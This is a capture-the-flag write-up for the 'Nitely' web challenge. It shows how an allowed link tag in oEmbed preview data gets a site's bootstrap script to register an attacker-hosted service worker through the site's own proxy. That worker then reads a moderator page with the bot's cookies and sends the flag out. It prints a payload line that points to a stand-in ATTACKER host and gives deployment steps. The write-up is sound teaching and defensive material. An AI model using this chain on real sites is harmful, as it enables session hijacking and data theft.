# Nitely

**niteCTF 2026 · Web** · payloads: [lure.html](lure.html), [oembed.json](oembed.json), [sw.js](sw.js)

## The service

Nitely is a link shortener. You submit a URL, the server fetches it to build a preview, and a review bot with moderator rights opens the result. The flag is on `/internal/review`, which only moderators can see.

The page has a strict policy, `script-src 'self'; worker-src 'self'`, so an ordinary injected script would not run.

## Finding what gets through

The preview function was missing from the handout, so I tested it on the live service with a different marker in every field:

- the page `<title>` and the link address are escaped;
- the `html` field of the page's **oEmbed** data is used, but only `<a>` tags survive.

A link that keeps its attributes does not look dangerous. Here it is enough.

## Two features that fit together

Every page loads this script:

```js
const runtimes = document.querySelectorAll(".preview-runtime");
const config = runtimes[runtimes.length - 1];          // the last one wins
const script = config.getAttribute("href");
navigator.serviceWorker.register(script, { scope: "/" });
```

It registers a service worker from the `href` of the last element with the class `preview-runtime`. It never checks who put that element on the page, and an `<a>` with this class counts.

A service worker must come from the site's own domain. That is where the second feature helps: `/proxy?url=...` returns any external file from Nitely's own address and keeps its content type. To the browser, and to the page's policy, my file is Nitely's file.

## The chain

1. Host `lure.html`, which points to `oembed.json`.
2. `oembed.json` returns `<a class="preview-runtime" href="/proxy?url=https://ATTACKER/sw.js">`.
3. Submit the lure. The link passes the filter and lands in the preview.
4. The bot opens the page, and the bootstrap script registers my worker for the whole site.
5. The worker requests `/internal/review` with the bot's cookies and sends the flag out through `/proxy`.

The strict policy on `/internal/review` does not help. It limits what that page may load, not who on the same site may read it.

## Trying it

Replace `ATTACKER` in the three files with your own host. Serve `sw.js` as `application/javascript` and `oembed.json` as `application/json`, then submit the address of `lure.html`.

## Flag

`nite{th3_l4st_runt1m3_w1ns_7c203ddb}`

## The lesson

- An HTML filter has to know what the site's own scripts do with classes and attributes. "Only links are allowed" was not safe here.
- A proxy that serves outside files from your main domain gives them your domain's trust. Use a separate domain for it.
